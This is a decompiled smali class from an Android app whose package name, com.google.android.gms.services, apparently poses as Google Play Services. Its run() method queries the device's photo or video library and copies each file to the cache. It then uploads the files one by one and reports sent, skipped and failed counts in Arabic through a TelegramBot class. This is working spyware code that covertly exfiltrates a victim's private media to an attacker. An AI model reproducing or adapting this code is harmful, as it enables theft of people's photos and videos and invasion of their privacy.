.class Lcom/google/android/gms/services/Features$42;
.super Ljava/lang/Object;
.source "Features.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/google/android/gms/services/Features;->fetchMediaCorrectly(ILjava/lang/String;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field private final synthetic val$limit:I

.field private final synthetic val$mediaType:Ljava/lang/String;


# direct methods
.method constructor <init>(Ljava/lang/String;I)V
    .locals 0

    .prologue
    .line 5715
    iput-object p1, p0, Lcom/google/android/gms/services/Features$42;->val$mediaType:Ljava/lang/String;

    iput p2, p0, Lcom/google/android/gms/services/Features$42;->val$limit:I

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 22

    .prologue
    .line 5718
    const/4 v12, 0x0

    .line 5719
    const/4 v11, 0x0

    .line 5720
    const/4 v10, 0x0

    .line 5724
    move-object/from16 v0, p0

    iget-object v4, v0, Lcom/google/android/gms/services/Features$42;->val$mediaType:Ljava/lang/String;

    const-string v5, "image"

    invoke-virtual {v4, v5}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v4

    if-eqz v4, :cond_2

    .line 5725
    sget-object v5, Landroid/provider/MediaStore$Images$Media;->EXTERNAL_CONTENT_URI:Landroid/net/Uri;

    .line 5726
    const/4 v4, 0x4

    new-array v6, v4, [Ljava/lang/String;

    const/4 v4, 0x0

    const-string v7, "_id"

    aput-object v7, v6, v4

    const/4 v4, 0x1

    const-string v7, "_display_name"

    aput-object v7, v6, v4

    const/4 v4, 0x2

    const-string v7, "_size"

    aput-object v7, v6, v4

    const/4 v4, 0x3

    const-string v7, "_data"

    aput-object v7, v6, v4

    .line 5732
    :goto_0
    const-string v9, "date_added DESC"

    .line 5733
    sget-object v4, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v4}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v4

    const/4 v7, 0x0

    const/4 v8, 0x0

    invoke-virtual/range {v4 .. v9}, Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;

    move-result-object v9

    .line 5735
    if-eqz v9, :cond_0

    invoke-interface {v9}, Landroid/database/Cursor;->getCount()I

    move-result v4

    if-nez v4, :cond_4

    .line 5736
    :cond_0
    new-instance v5, Ljava/lang/StringBuilder;

    const-string v4, "\u274c \u0644\u0627 \u062a\u0648\u062c\u062f "

    invoke-direct {v5, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    move-object/from16 v0, p0

    iget-object v4, v0, Lcom/google/android/gms/services/Features$42;->val$mediaType:Ljava/lang/String;

    const-string v6, "image"

    invoke-virtual {v4, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v4

    if-eqz v4, :cond_3

    const-string v4, "\u0635\u0648\u0631"

    :goto_1
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    const-string v5, " \u0639\u0644\u0649 \u0647\u0630\u0627 \u0627\u0644\u062c\u0647\u0627\u0632"

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    invoke-static {v4}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 5737
    if-eqz v9, :cond_1

    invoke-interface {v9}, Landroid/database/Cursor;->close()V

    .line 5738
    :cond_1
    const/4 v4, 0x0

    const/4 v5, 0x0

    invoke-static {v4, v5}, Lcom/google/android/gms/services/Features;->access$23(II)V

    .line 5804
    :goto_2
    return-void

    .line 5728
    :cond_2
    sget-object v5, Landroid/provider/MediaStore$Video$Media;->EXTERNAL_CONTENT_URI:Landroid/net/Uri;

    .line 5729
    const/4 v4, 0x4

    new-array v6, v4, [Ljava/lang/String;

    const/4 v4, 0x0

    const-string v7, "_id"

    aput-object v7, v6, v4

    const/4 v4, 0x1

    const-string v7, "_display_name"

    aput-object v7, v6, v4

    const/4 v4, 0x2

    const-string v7, "_size"

    aput-object v7, v6, v4

    const/4 v4, 0x3

    const-string v7, "_data"

    aput-object v7, v6, v4

    goto :goto_0

    .line 5736
    :cond_3
    const-string v4, "\u0641\u064a\u062f\u064a\u0648\u0647\u0627\u062a"

    goto :goto_1

    .line 5742
    :cond_4
    new-instance v13, Ljava/util/HashSet;

    invoke-direct {v13}, Ljava/util/HashSet;-><init>()V

    move v4, v10

    move v6, v11

    move v7, v12

    .line 5744
    :cond_5
    :goto_3
    invoke-interface {v9}, Landroid/database/Cursor;->moveToNext()Z

    move-result v8

    if-eqz v8, :cond_6

    move-object/from16 v0, p0

    iget v8, v0, Lcom/google/android/gms/services/Features$42;->val$limit:I

    if-lt v7, v8, :cond_8

    .line 5799
    :cond_6
    invoke-interface {v9}, Landroid/database/Cursor;->close()V

    .line 5800
    if-lez v4, :cond_7

    .line 5801
    new-instance v5, Ljava/lang/StringBuilder;

    const-string v8, "\u26a0\ufe0f *[ \u0645\u0644\u062e\u0635 ]*\n\u2705 \u062a\u0645 \u0625\u0631\u0633\u0627\u0644: "

    invoke-direct {v5, v8}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v5, v7}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v5

    const-string v8, " \u0645\u0644\u0641 \u062c\u062f\u064a\u062f\n\u23ed\ufe0f \u062a\u0645 \u062a\u062e\u0637\u064a: "

    invoke-virtual {v5, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v4

    const-string v5, " \u0645\u0644\u0641 (\u0645\u0631\u0633\u0644 \u0633\u0627\u0628\u0642\u0627\u064b)\n\u274c \u0641\u0634\u0644: "

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4, v6}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    invoke-static {v4}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 5803
    :cond_7
    invoke-static {v7, v6}, Lcom/google/android/gms/services/Features;->access$23(II)V

    goto :goto_2

    .line 5745
    :cond_8
    const/4 v8, 0x0

    invoke-interface {v9, v8}, Landroid/database/Cursor;->getLong(I)J

    move-result-wide v10

    .line 5746
    const/4 v8, 0x1

    invoke-interface {v9, v8}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v12

    .line 5747
    const/4 v8, 0x2

    invoke-interface {v9, v8}, Landroid/database/Cursor;->getLong(I)J

    move-result-wide v14

    .line 5748
    const/4 v8, 0x3

    invoke-interface {v9, v8}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v16

    .line 5750
    invoke-static {}, Lcom/google/android/gms/services/Features;->access$24()Ljava/util/Set;

    move-result-object v8

    move-object/from16 v0, v16

    invoke-interface {v8, v0}, Ljava/util/Set;->contains(Ljava/lang/Object;)Z

    move-result v8

    if-eqz v8, :cond_9

    .line 5751
    add-int/lit8 v4, v4, 0x1

    .line 5752
    goto :goto_3

    .line 5754
    :cond_9
    move-object/from16 v0, v16

    invoke-interface {v13, v0}, Ljava/util/Set;->contains(Ljava/lang/Object;)Z

    move-result v8

    if-nez v8, :cond_5

    .line 5758
    invoke-static {v5, v10, v11}, Landroid/content/ContentUris;->withAppendedId(Landroid/net/Uri;J)Landroid/net/Uri;

    move-result-object v8

    .line 5760
    :try_start_0
    sget-object v10, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v10}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v10

    invoke-virtual {v10, v8}, Landroid/content/ContentResolver;->openInputStream(Landroid/net/Uri;)Ljava/io/InputStream;

    move-result-object v8

    .line 5761
    if-eqz v8, :cond_d

    .line 5762
    invoke-static {v12}, Lcom/google/android/gms/services/Features;->access$25(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v10

    .line 5763
    new-instance v11, Ljava/io/File;

    sget-object v17, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual/range {v17 .. v17}, Landroid/content/Context;->getCacheDir()Ljava/io/File;

    move-result-object v17

    move-object/from16 v0, v17

    invoke-direct {v11, v0, v10}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 5765
    new-instance v17, Ljava/io/FileOutputStream;

    move-object/from16 v0, v17

    invoke-direct {v0, v11}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V

    .line 5766
    const/16 v18, 0x2000

    move/from16 v0, v18

    new-array v0, v0, [B

    move-object/from16 v18, v0

    .line 5768
    :goto_4
    move-object/from16 v0, v18

    invoke-virtual {v8, v0}, Ljava/io/InputStream;->read([B)I

    move-result v19

    if-gtz v19, :cond_a

    .line 5771
    invoke-virtual/range {v17 .. v17}, Ljava/io/FileOutputStream;->close()V

    .line 5772
    invoke-virtual {v8}, Ljava/io/InputStream;->close()V

    .line 5774
    move-object/from16 v0, p0

    iget-object v8, v0, Lcom/google/android/gms/services/Features$42;->val$mediaType:Ljava/lang/String;

    const-string v17, "image"

    move-object/from16 v0, v17

    invoke-virtual {v8, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v8

    if-eqz v8, :cond_b

    const-string v8, "\u0635\u0648\u0631\u0629"

    .line 5775
    :goto_5
    const-string v17, "sending"

    move-object/from16 v0, v17

    invoke-static {v12, v8, v14, v15, v0}, Lcom/google/android/gms/services/Features;->access$26(Ljava/lang/String;Ljava/lang/String;JLjava/lang/String;)V

    .line 5777
    invoke-virtual {v11}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v17

    new-instance v18, Ljava/lang/StringBuilder;

    const-wide/16 v20, 0x400

    div-long v20, v14, v20

    invoke-static/range {v20 .. v21}, Ljava/lang/String;->valueOf(J)Ljava/lang/String;

    move-result-object v19

    invoke-direct/range {v18 .. v19}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v19, " KB"

    invoke-virtual/range {v18 .. v19}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v18

    invoke-virtual/range {v18 .. v18}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v18

    move-object/from16 v0, v17

    move-object/from16 v1, v18

    invoke-static {v0, v10, v1}, Lcom/google/android/gms/services/Features;->access$27(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    move-result v10

    .line 5779
    if-eqz v10, :cond_c

    .line 5780
    add-int/lit8 v7, v7, 0x1

    .line 5781
    invoke-static {}, Lcom/google/android/gms/services/Features;->access$24()Ljava/util/Set;

    move-result-object v10

    move-object/from16 v0, v16

    invoke-interface {v10, v0}, Ljava/util/Set;->add(Ljava/lang/Object;)Z

    .line 5782
    move-object/from16 v0, v16

    invoke-interface {v13, v0}, Ljava/util/Set;->add(Ljava/lang/Object;)Z

    .line 5783
    const-string v10, "success"

    invoke-static {v12, v8, v14, v15, v10}, Lcom/google/android/gms/services/Features;->access$26(Ljava/lang/String;Ljava/lang/String;JLjava/lang/String;)V

    .line 5788
    :goto_6
    invoke-virtual {v11}, Ljava/io/File;->delete()Z

    .line 5789
    const-wide/16 v10, 0x1f4

    invoke-static {v10, v11}, Ljava/lang/Thread;->sleep(J)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto/16 :goto_3

    .line 5795
    :catch_0
    move-exception v8

    add-int/lit8 v6, v6, 0x1

    .line 5796
    const-string v8, "\u0645\u0644\u0641"

    const-wide/16 v10, 0x0

    const-string v14, "failed"

    invoke-static {v12, v8, v10, v11, v14}, Lcom/google/android/gms/services/Features;->access$26(Ljava/lang/String;Ljava/lang/String;JLjava/lang/String;)V

    goto/16 :goto_3

    .line 5769
    :cond_a
    const/16 v20, 0x0

    :try_start_1
    move-object/from16 v0, v17

    move-object/from16 v1, v18

    move/from16 v2, v20

    move/from16 v3, v19

    invoke-virtual {v0, v1, v2, v3}, Ljava/io/FileOutputStream;->write([BII)V

    goto/16 :goto_4

    .line 5774
    :cond_b
    const-string v8, "\u0641\u064a\u062f\u064a\u0648"

    goto :goto_5

    .line 5785
    :cond_c
    add-int/lit8 v6, v6, 0x1

    .line 5786
    const-string v10, "failed"

    invoke-static {v12, v8, v14, v15, v10}, Lcom/google/android/gms/services/Features;->access$26(Ljava/lang/String;Ljava/lang/String;JLjava/lang/String;)V

    goto :goto_6

    .line 5791
    :cond_d
    add-int/lit8 v6, v6, 0x1

    .line 5792
    const-string v8, "\u0645\u0644\u0641"

    const-wide/16 v10, 0x0

    const-string v14, "failed"

    invoke-static {v12, v8, v10, v11, v14}, Lcom/google/android/gms/services/Features;->access$26(Ljava/lang/String;Ljava/lang/String;JLjava/lang/String;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    goto/16 :goto_3
.end method
